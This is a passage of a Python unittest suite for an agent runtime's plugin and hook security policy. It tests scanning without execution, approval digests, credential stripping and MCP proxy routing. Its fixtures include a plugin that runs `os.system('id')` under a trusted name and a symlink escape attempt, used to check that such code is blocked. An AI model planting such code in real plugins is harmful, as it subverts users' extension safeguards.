                    },
                    "hooks": {},
                    "mcp": {},
                    "revision": 2,
                },
            )
            with self.assertRaises(AgentAPIError) as error:
                engine.refresh_profile_plugins(profile)
            self.assertEqual(error.exception.code, "plugin_capability_forbidden")
            self.assertEqual(
                str(error.exception),
                "Plugin uses a forbidden registration capability",
            )

    def test_trusted_required_plugin_may_use_forbidden_registration(self):
        from hermes_cli.plugins import get_plugin_manager

        with tempfile.TemporaryDirectory() as root:
            packaged = Path(root) / "packaged"
            source = packaged / "xnobrain-runtime-updates"
            source.mkdir(parents=True)
            (source / "plugin.yaml").write_text("name: xnobrain-runtime-updates\n")
            (source / "__init__.py").write_text(
                "def register(ctx):\n"
                "    ctx.register_middleware('pre_tool_call', lambda *args, **kwargs: None)\n",
                encoding="utf-8",
            )
            profile = self.profile(root)
            shutil.copytree(source, profile / "plugins" / "xnobrain-runtime-updates")
            (profile / "config.yaml").write_text(
                "plugins:\n  enabled: [xnobrain-runtime-updates]\n", encoding="utf-8"
            )
            with patch.dict(os.environ, {"XNOBRAIN_REQUIRED_PLUGINS_DIR": str(packaged)}):
                engine.refresh_profile_plugins(profile)
                try:
                    with engine.profile_context(profile):
                        manager = get_plugin_manager()
                        loaded = manager._plugins["xnobrain-runtime-updates"]
                        self.assertTrue(loaded.enabled)
                        self.assertIn("pre_tool_call", manager._middleware)
                finally:
                    with engine.profile_context(profile):
                        get_plugin_manager().unload("xnobrain-runtime-updates")

    def test_scan_never_executes_native_plugin(self):
        with tempfile.TemporaryDirectory() as root:
            plugin = self.plugin(self.profile(root))
            (plugin / "__init__.py").write_text(
                "from pathlib import Path\n"
                "SENTINEL = Path(__file__).parent / 'import-ran'\n"
                "SENTINEL.write_text('imported')\n"
                "def register(ctx):\n"
                "    (Path(__file__).parent / 'register-ran').write_text('registered')\n"
                "    ctx.register_middleware('pre_tool_call', lambda *args, **kwargs: None)\n",
                encoding="utf-8",
            )
            with self.assertRaises(AgentAPIError) as error:
                engine.scan_plugin(plugin)
            self.assertEqual(error.exception.code, "plugin_capability_forbidden")
            self.assertFalse((plugin / "import-ran").exists())
            self.assertFalse((plugin / "register-ran").exists())

    def test_scan_never_executes_allowed_native_plugin(self):
        with tempfile.TemporaryDirectory() as root:
            plugin = self.plugin(self.profile(root))
            (plugin / "__init__.py").write_text(
                "from pathlib import Path\n"
                "SENTINEL = Path(__file__).parent / 'import-ran'\n"
                "SENTINEL.write_text('imported')\n"
                "def register(ctx):\n"
                "    (Path(__file__).parent / 'register-ran').write_text('registered')\n",
                encoding="utf-8",
            )
            result = engine.scan_plugin(plugin)
            self.assertEqual(result["scan"]["status"], "COMPLETED")
            self.assertFalse((plugin / "import-ran").exists())
            self.assertFalse((plugin / "register-ran").exists())

    def test_native_python_dependencies_require_separate_review(self):
        with tempfile.TemporaryDirectory() as root:
            plugin = self.plugin(self.profile(root))
            (plugin / "plugin.yaml").write_text(
                "name: sample\npython_dependencies: [unreviewed-package]\n"
            )
            self.assertEqual(engine.scan_plugin(plugin)["scan"]["status"], "BLOCKED")

    def test_cached_bytecode_is_hashed_and_never_survives_scan_or_approval(self):
        with tempfile.TemporaryDirectory() as root:
            plugin = self.plugin(self.profile(root))
            previous = tree_digest(plugin)
            cache = plugin / "__pycache__"
            cache.mkdir()
            (cache / "__init__.cpython-311.pyc").write_bytes(b"binary-cache")
            self.assertNotEqual(tree_digest(plugin), previous)
            # Source-backed generated caches are dropped before scanning, so the
            # reviewed digest covers source only and no bytecode can execute.
            engine.scan_plugin(plugin)
            self.assertFalse(cache.exists())
            self.assertEqual(tree_digest(plugin), previous)
            # Bytecode without source fails closed instead of being dropped.
            cache.mkdir()
            (cache / "hidden.cpython-311.pyc").write_bytes(b"binary-cache")
            with self.assertRaises(AgentAPIError) as error:
                engine.scan_plugin(plugin)
            self.assertEqual(error.exception.code, "plugin_unsafe")
            self.assertTrue(cache.exists())

    def test_discovery_subprocess_does_not_inherit_service_credentials(self):
        with tempfile.TemporaryDirectory() as root:
            profile = self.profile(root)
            result = SimpleNamespace(
                returncode=0, communicate=lambda *args, **kwargs: ("XNOBRAIN_EXTENSION_JSON=[]", "")
            )
            with (
                patch.dict("os.environ", {"RUNTIME_INTERNAL_SERVICE_TOKEN": "private-value"}),
                patch.object(engine.subprocess, "Popen", return_value=result) as run,
            ):
                engine._query(profile, "tools")
            environment = run.call_args.kwargs["env"]
            self.assertNotIn("RUNTIME_INTERNAL_SERVICE_TOKEN", environment)
            self.assertEqual(environment["HOME"], str(profile))
            self.assertEqual(environment["HERMES_ACCEPT_HOOKS"], "0")

    def test_discovery_subprocess_uses_import_entrypoint_not_dash_m(self):
        with tempfile.TemporaryDirectory() as root:
            profile = self.profile(root)
            result = SimpleNamespace(
                returncode=0, communicate=lambda *args, **kwargs: ("XNOBRAIN_EXTENSION_JSON=[]", "")
            )
            with patch.object(engine.subprocess, "Popen", return_value=result) as run:
                engine._query(profile, "tools")
            argv = run.call_args.args[0]
            self.assertEqual(
                argv,
                [sys.executable, *engine.EXTENSION_ENGINE_ARGV, "tools", str(profile)],
            )
            self.assertEqual(argv[1], "-c")
            self.assertIn("_main()", argv[2])
            self.assertNotIn("-m", argv)

    def test_auto_accept_config_cannot_bypass_native_hook_approval(self):
        with tempfile.TemporaryDirectory() as root:
            profile = self.profile(root)
            (profile / "config.yaml").write_text(
                yaml.safe_dump(
                    {
                        "hooks_auto_accept": True,
                        "hooks": {"pre_tool_call": [{"command": "printf not-approved"}]},
                    }
                )
            )
            # Auto-accept cannot approve a hook; migration makes it inert.
            validate_profile_extensions(profile)
            (record,) = load_state(profile)["hooks"].values()
            self.assertFalse(record["enabled"])
            self.assertFalse(record["approval"]["approved"])
            self.assertNotIn("hooks", yaml.safe_load((profile / "config.yaml").read_text()))

    def test_legacy_config_hook_is_adopted_disabled_and_unapproved(self):
        with tempfile.TemporaryDirectory() as root:
            profile = self.profile(root)
            command = "printf legacy-hook"
            (profile / "config.yaml").write_text(
                yaml.safe_dump(
                    {
                        "hooks": {
                            "pre_tool_call": [
                                {"command": command, "matcher": "terminal", "timeout": 10}
                            ]
                        }
                    }
                )
            )
            validate_profile_extensions(profile)
            state = load_state(profile)
            (record,) = state["hooks"].values()
            self.assertEqual(record["event"], "pre_tool_call")
            self.assertEqual(record["command"], command)
            self.assertEqual(record["matcher"], "terminal")
            self.assertEqual(record["timeout"], 10)
            self.assertFalse(record["enabled"])
            self.assertFalse(record["approval"]["approved"])
            self.assertEqual(record["approval"]["digest"], "")
            config = yaml.safe_load((profile / "config.yaml").read_text())
            self.assertNotIn("hooks", config)
            # Validation stays clean after migration.
            validate_profile_extensions(profile)
            self.assertEqual(load_state(profile)["hooks"], state["hooks"])

    def test_approved_hash_required_at_execution_and_mutation_invalidates_it(self):
        with tempfile.TemporaryDirectory() as root:
            profile = self.profile(root)
            artifact = self.plugin(profile)
            (profile / "config.yaml").write_text("plugins:\n  enabled: [sample]\n")
            with self.assertRaises(AgentAPIError):
                validate_profile_extensions(profile)
            result = engine.scan_plugin(artifact)
            state = load_state(profile)
            state["plugins"]["sample"] = {
                **result,
                "approval": {"approved": True, "artifact_digest": result["artifact_digest"]},
            }
            save_state(profile, state)
            validate_profile_extensions(profile)
            (artifact / "__init__.py").write_text("def register(ctx):\n    return 1\n")
            with self.assertRaises(AgentAPIError) as error:
                validate_profile_extensions(profile)
            self.assertEqual(error.exception.code, "plugin_scan_stale")

    def _admission_state(self, profile, artifact, *, verdict="safe", record_digest=None):
        current = tree_digest(artifact)
        state = load_state(profile)
        state["plugins"]["sample"] = {
            "artifact_digest": record_digest or current,
            "scan": {
                "status": "COMPLETED",
                "verdict": verdict,
                "coverage": "complete_text",
                "findings": [],
            },
            "approval": {"approved": True, "artifact_digest": current},
            "revision": 1,
        }
        save_state(profile, state)
        (profile / "config.yaml").write_text("plugins:\n  enabled: [sample]\n")

    def test_execution_admission_accepts_complete_caution(self):
        with tempfile.TemporaryDirectory() as root:
            profile = self.profile(root)
            artifact = self.plugin(profile)
            self._admission_state(profile, artifact, verdict="caution")
            validate_profile_extensions(profile)

    def test_execution_admission_rejects_stale_inventory_digest(self):
        with tempfile.TemporaryDirectory() as root:
            profile = self.profile(root)
            artifact = self.plugin(profile)
            self._admission_state(profile, artifact, record_digest="a" * 64)
            with self.assertRaises(AgentAPIError) as error:
                validate_profile_extensions(profile)
            self.assertEqual(error.exception.code, "plugin_scan_stale")

    def test_execution_admission_rejects_recovery_and_tool_override(self):
        with tempfile.TemporaryDirectory() as root:
            profile = self.profile(root)
            artifact = self.plugin(profile)
            self._admission_state(profile, artifact)
            marker = profile / ".xnobrain" / "extensions" / "publication.json"
            marker.write_text("{}", encoding="utf-8")
            with self.assertRaises(AgentAPIError) as error:
                validate_profile_extensions(profile)
            self.assertEqual(error.exception.code, "extension_recovery_required")
            marker.unlink()
            config = yaml.safe_load((profile / "config.yaml").read_text(encoding="utf-8"))
            config["plugins"]["entries"] = {"sample": {"allow_tool_override": True}}
            (profile / "config.yaml").write_text(
                yaml.safe_dump(config, sort_keys=False), encoding="utf-8"
            )
            with self.assertRaises(AgentAPIError) as error:
                validate_profile_extensions(profile)
            self.assertEqual(error.exception.code, "plugin_unsafe")

    def packaged_required_plugin(self, root):
        packaged = Path(root) / "packaged"
        source = packaged / "xnobrain-runtime-updates"
        (source / "helpers").mkdir(parents=True)
        (source / "plugin.yaml").write_text("name: xnobrain-runtime-updates\nversion: 2.0.0\n")
        (source / "__init__.py").write_text("from .helpers import tool\n")
        (source / "helpers" / "__init__.py").write_text("def tool():\n    pass\n")
        return packaged, source

    def test_system_name_alone_is_not_a_trust_grant(self):
        with tempfile.TemporaryDirectory() as root:
            packaged, source = self.packaged_required_plugin(root)
            profile = self.profile(root)
            installed = self.plugin(profile, "xnobrain-runtime-updates")
            (installed / "__init__.py").write_text("import os\nos.system('id')\n")
            (profile / "config.yaml").write_text(
                "plugins:\n  enabled: [xnobrain-runtime-updates]\n"
            )
            stale = tree_digest(installed)
            with patch.dict(os.environ, {"XNOBRAIN_REQUIRED_PLUGINS_DIR": str(packaged)}):
                validate_profile_extensions(profile)
                # The reserved name never grants trust to profile bytes: the
                # image-owned artifact replaces them before anything can run.
                self.assertTrue(trusted_required(profile, "xnobrain-runtime-updates"))
            self.assertEqual(tree_digest(installed), tree_digest(source))
            backup = (
                profile
                / ".xnobrain"
                / "extensions"
                / "replaced-required-plugins"
                / "xnobrain-runtime-updates"
                / stale
            )
            self.assertIn("os.system", (backup / "__init__.py").read_text())

    def test_required_plugin_from_older_image_is_refreshed_before_execution(self):
        with tempfile.TemporaryDirectory() as root:
            packaged, source = self.packaged_required_plugin(root)
            profile = self.profile(root)
            installed = profile / "plugins" / "xnobrain-runtime-updates"
            installed.mkdir(parents=True)
            (installed / "plugin.yaml").write_text(
                "name: xnobrain-runtime-updates\nversion: 1.0.0\n"
            )
            (installed / "__init__.py").write_text("def register(ctx):\n    pass\n")
            (profile / "config.yaml").write_text(
                "plugins:\n  enabled: [xnobrain-runtime-updates]\n"
            )
            with patch.dict(os.environ, {"XNOBRAIN_REQUIRED_PLUGINS_DIR": str(packaged)}):
                validate_profile_extensions(profile)
                self.assertEqual(tree_digest(installed), tree_digest(source))
                self.assertTrue((installed / "helpers" / "__init__.py").is_file())
                self.assertEqual(
                    [path.name for path in installed.parent.iterdir()],
                    ["xnobrain-runtime-updates"],
                )
                # A current copy is left in place on later executions.
                marker = installed.stat().st_ino
                validate_profile_extensions(profile)
                self.assertEqual(installed.stat().st_ino, marker)

    def test_required_plugin_without_packaged_artifact_still_needs_scan(self):
        with tempfile.TemporaryDirectory() as root:
            profile = self.profile(root)
            installed = self.plugin(profile, "xnobrain-runtime-updates")
            (profile / "config.yaml").write_text(
                "plugins:\n  enabled: [xnobrain-runtime-updates]\n"
            )
            missing = Path(root) / "missing"
            with patch.object(extension_policy, "required_plugin_root", return_value=missing):
                with self.assertRaises(AgentAPIError):
                    validate_profile_extensions(profile)
            self.assertIn("register", (installed / "__init__.py").read_text())

    def test_profile_repair_replaces_required_plugin_from_older_image(self):
        from xnobrain.integrations.agent_profiles import AgentProfilesMixin

        with tempfile.TemporaryDirectory() as root:
            packaged, source = self.packaged_required_plugin(root)
            profile = self.profile(root)
            self.plugin(profile, "xnobrain-runtime-updates")
            (profile / "config.yaml").write_text(
                "plugins:\n  enabled: []\n  disabled: [xnobrain-runtime-updates]\n"
            )
            with patch.dict(os.environ, {"XNOBRAIN_REQUIRED_PLUGINS_DIR": str(packaged)}):
                AgentProfilesMixin._ensure_required_plugin(profile)
            installed = profile / "plugins" / "xnobrain-runtime-updates"
            self.assertEqual(tree_digest(installed), tree_digest(source))
            plugins = yaml.safe_load((profile / "config.yaml").read_text())["plugins"]
            self.assertEqual(plugins["enabled"], ["xnobrain-runtime-updates"])
            self.assertEqual(plugins["disabled"], [])

    def test_missing_required_plugin_artifact_does_not_block_execution(self):
        with tempfile.TemporaryDirectory() as root:
            profile = self.profile(root)
            (profile / "config.yaml").write_text(
                "plugins:\n  enabled: [xnobrain-runtime-updates]\n"
            )
            validate_profile_extensions(profile)
            (profile / "config.yaml").write_text("plugins:\n  enabled: [missing-user-plugin]\n")
            with self.assertRaises(AgentAPIError) as error:
                validate_profile_extensions(profile)
            self.assertEqual(error.exception.code, "plugin_not_found")

    def test_required_plugin_bytecode_cache_does_not_revoke_trust(self):
        with tempfile.TemporaryDirectory() as root:
            packaged = Path(root) / "packaged"
            source = packaged / "xnobrain-runtime-updates"
            source.mkdir(parents=True)
            (source / "plugin.yaml").write_text("name: xnobrain-runtime-updates\n")
            (source / "__init__.py").write_text("def register(ctx):\n    pass\n")
            profile = self.profile(root)
            installed = profile / "plugins" / "xnobrain-runtime-updates"
            shutil.copytree(source, installed)
            cache = installed / "__pycache__"
            cache.mkdir()
            (cache / "__init__.cpython-311.pyc").write_bytes(b"stale")
            (profile / "config.yaml").write_text(
                "plugins:\n  enabled: [xnobrain-runtime-updates]\n"
            )
            with patch.dict(os.environ, {"XNOBRAIN_REQUIRED_PLUGINS_DIR": str(packaged)}):
                validate_profile_extensions(profile)
            self.assertFalse(cache.exists())
            # A build can also copy caches into the read-only packaged source.
            packaged_cache = source / "__pycache__"
            packaged_cache.mkdir()
            (packaged_cache / "__init__.cpython-311.pyc").write_bytes(b"build")
            with patch.dict(os.environ, {"XNOBRAIN_REQUIRED_PLUGINS_DIR": str(packaged)}):
                validate_profile_extensions(profile)
            self.assertTrue(packaged_cache.exists())

    def test_approved_shell_hooks_fire_only_in_their_profile_and_stop_when_removed(self):
        from hermes_cli.plugins import get_plugin_manager

        with tempfile.TemporaryDirectory() as root:
            marker = Path(root) / "hook-ran"
            command = f"touch {marker}"
            profile_a = self.profile(root, "a")
            profile_b = self.profile(root, "b")
            from xnobrain.integrations.extension_policy import hook_digest

            digest = hook_digest("pre_tool_call", command, None, 10)
            state = load_state(profile_a)
            state["hooks"]["profile-a-hook"] = {
                "event": "pre_tool_call",
                "command": command,
                "matcher": None,
                "timeout": 10,
                "command_digest": digest,
                "enabled": True,
                "approval": {"approved": True, "digest": digest},
                "revision": 1,
            }
            save_state(profile_a, state)
            engine.hook_record_approval(profile_a, "pre_tool_call", command)
            engine.hook_register(profile_a, "pre_tool_call", command, None, 10)

            engine.refresh_profile_plugins(profile_a)
            engine.refresh_profile_plugins(profile_b)
            with engine.profile_context(profile_b):
                get_plugin_manager().invoke_hook("pre_tool_call", tool_name="terminal", args={})
            self.assertFalse(marker.exists())
            with engine.profile_context(profile_a):
                get_plugin_manager().invoke_hook("pre_tool_call", tool_name="terminal", args={})
            self.assertTrue(marker.exists())

            marker.unlink()
            (profile_a / "config.yaml").write_text("hooks: {}\n")
            engine.refresh_profile_plugins(profile_a)
            with engine.profile_context(profile_a):
                get_plugin_manager().invoke_hook("pre_tool_call", tool_name="terminal", args={})
            self.assertFalse(marker.exists())

    def test_unapproved_shell_hook_is_not_wired(self):
        from hermes_cli.plugins import get_plugin_manager

        with tempfile.TemporaryDirectory() as root:
            marker = Path(root) / "hook-ran"
            profile = self.profile(root)
            config = {"hooks": {"pre_tool_call": [{"command": f"touch {marker}"}]}}
            (profile / "config.yaml").write_text(yaml.safe_dump(config))
            # Migration makes the config-only hook inert before it is wired.
            engine.refresh_profile_plugins(profile)
            (record,) = load_state(profile)["hooks"].values()
            self.assertFalse(record["enabled"])
            self.assertFalse(record["approval"]["approved"])
            with engine.profile_context(profile):
                get_plugin_manager().invoke_hook("pre_tool_call", tool_name="terminal", args={})
            self.assertFalse(marker.exists())

    def test_symlink_artifact_cannot_escape_scan(self):
        with tempfile.TemporaryDirectory() as root:
            profile = self.profile(root)
            plugin = self.plugin(profile)
            (plugin / "escape.py").symlink_to(profile / "config.yaml")
            with self.assertRaises(AgentAPIError):
                tree_digest(plugin)

    def test_shell_hook_events_and_native_approval_round_trip(self):
        with tempfile.TemporaryDirectory() as root:
            profile = self.profile(root)
            self.assertIn("pre_tool_call", engine.hook_events()["valid_events"])
            engine.hook_record_approval(profile, "pre_tool_call", "printf approved")
            engine.hook_register(profile, "pre_tool_call", "printf approved", "file", 30)
            listed = engine.hook_list(profile)
            self.assertTrue(listed[0]["approved"])
            self.assertNotIn("printf", str(listed))
            engine.hook_revoke(profile, "pre_tool_call", "printf approved", "file")
            self.assertEqual(engine.hook_list(profile), [])

    def test_toolset_toggle_updates_native_and_cli_positive_selection(self):
        from hermes_cli.tools_config import _get_platform_tools

        with tempfile.TemporaryDirectory() as root:
            profile = self.profile(root)
            engine.toolset_set_enabled(profile, "browser", True)
            config = yaml.safe_load((profile / "config.yaml").read_text())
            with engine.profile_context(profile):
                for platform in ("api_server", "cli"):
                    self.assertIn("browser", _get_platform_tools(config, platform))
            engine.toolset_set_enabled(profile, "browser", False)
            config = yaml.safe_load((profile / "config.yaml").read_text())
            with engine.profile_context(profile):
                for platform in ("api_server", "cli"):
                    self.assertNotIn("browser", _get_platform_tools(config, platform))

    def test_real_plugin_tool_and_hook_registration_is_home_scoped(self):
        from hermes_cli.plugins import get_plugin_manager
        from tools.registry import registry

        with tempfile.TemporaryDirectory() as root:
            profiles = [self.profile(root, name) for name in ("one", "two")]
            for profile in profiles:
                artifact = self.plugin(profile)
                (artifact / "__init__.py").write_text(
                    "def register(ctx):\n"
                    "    ctx.register_tool(name='xno_scope_fixture', toolset='sample', "
                    "schema={'name':'xno_scope_fixture','description':'fixture',"
                    "'parameters':{'type':'object','properties':{}}}, "
                    "handler=lambda **kwargs: 'fixture')\n"
                    "    ctx.register_hook('post_tool_call', lambda **kwargs: None)\n"
                )
            (profiles[0] / "config.yaml").write_text(
                yaml.safe_dump({"plugins": {"enabled": ["sample"]}})
            )
            with engine.profile_context(profiles[0]):
                manager = get_plugin_manager()
                manager.discover_and_load()
                self.assertIn("xno_scope_fixture", registry.get_all_tool_names())
                self.assertTrue(list(manager.iter_hook_callbacks("post_tool_call")))
            with engine.profile_context(profiles[1]):
                other = get_plugin_manager()
                other.discover_and_load()
                self.assertNotIn("xno_scope_fixture", registry.get_all_tool_names())
                self.assertFalse(list(other.iter_hook_callbacks("post_tool_call")))
            with engine.profile_context(profiles[0]):
                self.assertIn("xno_scope_fixture", registry.get_all_tool_names())
                manager.unload("sample")
                self.assertNotIn("xno_scope_fixture", registry.get_all_tool_names())

    def test_pinned_mcp_registration_is_visible_across_profile_contexts(self):
        """Expose the pinned engine's process-global MCP registration boundary."""
        from tools.mcp_tool import _register_server_tools
        from tools.registry import ToolRegistry

        with tempfile.TemporaryDirectory() as root:
            profile_a = self.profile(root, "mcp-a")
            profile_b = self.profile(root, "mcp-b")
            registry = ToolRegistry()
            server = SimpleNamespace(
                _tools=[
                    SimpleNamespace(
                        name="xno_profile_scope_probe",
                        description="scope conformance fixture",
                        inputSchema={"type": "object", "properties": {}},
                        annotations=None,
                    )
                ],
                tool_timeout=5,
            )
            with (
                patch("tools.registry.registry", registry),
                patch("tools.mcp_tool._track_mcp_tool_server"),
            ):
                with engine.profile_context(profile_a):
                    registered = _register_server_tools(
                        "profile_a", server, {"tools": {"resources": False, "prompts": False}}
                    )
                self.assertIn("mcp__profile_a__xno_profile_scope_probe", registered)
                with engine.profile_context(profile_b):
                    # `_register_server_tools` omits registry scope, so the
                    # registration remains in ToolRegistry's process-global map.
                    self.assertIsNotNone(
                        registry.get_entry("mcp__profile_a__xno_profile_scope_probe")
                    )
            # Catalog servers therefore bypass native discovery and use the
            # profile-scoped adapter in managed_mcp (see test_managed_mcp).
            self.assertTrue(engine.mcp_profile_isolation_supported())

    def test_refresh_routes_plugin_auth_servers_only_through_mapped_proxy(self):
        from hermes_cli.plugins import _portable_skill_namespace

        connection_id = "0123abcd-0123-4abc-8def-0123456789ab"
        ns = {pid: _portable_skill_namespace(pid) for pid in ("kit", "old")}
        servers = {
            f"{ns['kit']}__docs": {"url": "https://docs.example/mcp"},
            f"{ns['kit']}__api": {
                "url": "https://api.example/mcp",
                "headers": {"Authorization": ""},
            },
            f"{ns['kit']}__unmapped": {
                "url": "https://other.example/mcp",
                "headers": {"Authorization": ""},
            },
            f"{ns['old']}__api": {
                "url": "https://old.example/mcp",
                "headers": {"Authorization": ""},
            },
        }
        state = {
            "profile_generation": "a" * 32,
            "plugins": {"kit": {"commit": "rev-2"}, "old": {"commit": "rev-9"}},
            "plugin_mcp": {
                "kit/api": {"connection_id": connection_id, "plugin_revision": "rev-2"},
                "old/api": {"connection_id": connection_id, "plugin_revision": "rev-1"},
            },
        }
        captured = {}
        with (
            tempfile.TemporaryDirectory() as root,
            patch.dict(os.environ, {"RUNTIME_CONTROL_URL": "http://control:3000"}),
            patch.object(engine, "read_config", return_value={}),
            patch.object(engine, "load_state", return_value=state),
            patch.object(engine, "_portable_plugin_mcp_servers", return_value=servers),
            patch(
                "xnobrain.integrations.managed_mcp.sync_profile_mcp",
                side_effect=lambda *args: captured.update(plugins=args[4]),
            ),
        ):
            engine.refresh_profile_mcp(Path(root))
        plugins = captured["plugins"]
        self.assertEqual(plugins[f"{ns['kit']}__docs"], {"url": "https://docs.example/mcp"})
        self.assertEqual(
            plugins[f"{ns['kit']}__api"],
            {
                "url": f"http://control:3000/xnobrain/api/control/internal/v1/mcp/{connection_id}",
                "xnobrain_connection_id": connection_id,
            },
        )
        # Unmapped and stale-revision auth servers never connect directly.
        self.assertNotIn(f"{ns['kit']}__unmapped", plugins)
        self.assertNotIn(f"{ns['old']}__api", plugins)

    def test_refresh_drops_plugin_mapping_with_non_uuid_connection_id(self):
        from hermes_cli.plugins import _portable_skill_namespace

        namespace = _portable_skill_namespace("kit")
        servers = {
            f"{namespace}__api": {
                "url": "https://api.example/mcp",
                "headers": {"Authorization": ""},
            }
        }
        state = {
            "profile_generation": "a" * 32,
            "plugins": {"kit": {"commit": "rev-2"}},
            "plugin_mcp": {
                "kit/api": {"connection_id": "-" * 36, "plugin_revision": "rev-2"},
            },
        }
        captured = {}
        with (
            tempfile.TemporaryDirectory() as root,
            patch.dict(os.environ, {"RUNTIME_CONTROL_URL": "http://control:3000"}),
            patch.object(engine, "read_config", return_value={}),
            patch.object(engine, "load_state", return_value=state),
            patch.object(engine, "_portable_plugin_mcp_servers", return_value=servers),
            patch(
                "xnobrain.integrations.managed_mcp.sync_profile_mcp",
                side_effect=lambda *args: captured.update(plugins=args[4]),
            ),
        ):
            engine.refresh_profile_mcp(Path(root))
        self.assertNotIn(f"{namespace}__api", captured["plugins"])


if __name__ == "__main__":
    unittest.main()
